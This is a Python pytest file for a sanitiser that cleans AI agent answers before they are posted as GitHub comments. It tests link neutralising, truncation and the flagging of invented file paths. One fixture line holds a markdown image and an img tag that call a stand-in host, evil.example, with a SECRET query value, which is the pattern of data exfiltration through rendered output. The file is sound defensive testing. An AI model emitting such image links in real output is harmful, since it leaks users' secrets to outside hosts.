"""Run: python -m pytest adk_agent"""
import subprocess

import postprocess


def test_untrusted_markup_is_neutralised_outside_code():
    text = (
        "See ![x](https://evil.example/?q=SECRET) and <img src=https://evil.example/a.png>\n"
        "Thanks @octocat, read [the docs](https://evil.example/docs) or https://evil.example/now\n"
        "Related: [#12](https://github.com/o/r/issues/12)\n"
        "```python\nitems: List<int> = fetch('https://api.example/v1')  # @decorator\n```\n"
        "Inline `Map<String, @Nullable T>` stays.\n"
    )
    out = postprocess.sanitize(text)
    assert "evil.example/?q=SECRET" not in out and "<img" not in out
    assert "`@octocat`" in out                                   # no notification
    assert "read the docs or `https://evil.example/now`" in out  # not clickable
    assert "[#12](https://github.com/o/r/issues/12)" in out      # github links survive
    assert "List<int> = fetch('https://api.example/v1')  # @decorator" in out
    assert "`Map<String, @Nullable T>`" in out


def test_long_answers_are_cut_with_the_code_fence_closed():
    text = "intro\n```python\n" + "x = 1\n" * 2000
    out = postprocess.sanitize(text)
    assert len(out) < postprocess.MAX_CHARS + 50
    assert out.count("```") % 2 == 0 and out.endswith("_(shortened)_")


def test_paths_that_do_not_exist_are_flagged(tmp_path):
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "models.py").write_text("x = 1\n")
    subprocess.run(["git", "-C", str(tmp_path), "init", "-q"], check=True)
    subprocess.run(["git", "-C", str(tmp_path), "add", "."], check=True)

    answer = "The bug is in `src/models.py:42`, called from `models.py` and `src/invented.py`."
    assert postprocess.missing_paths(answer, str(tmp_path)) == ["src/invented.py"]

    comment = postprocess.as_comment(answer, ["src/invented.py"])
    assert comment.startswith("> [!NOTE]\n> AI-generated analysis")
    assert "cites files that do not exist" in comment and "<details>" in comment
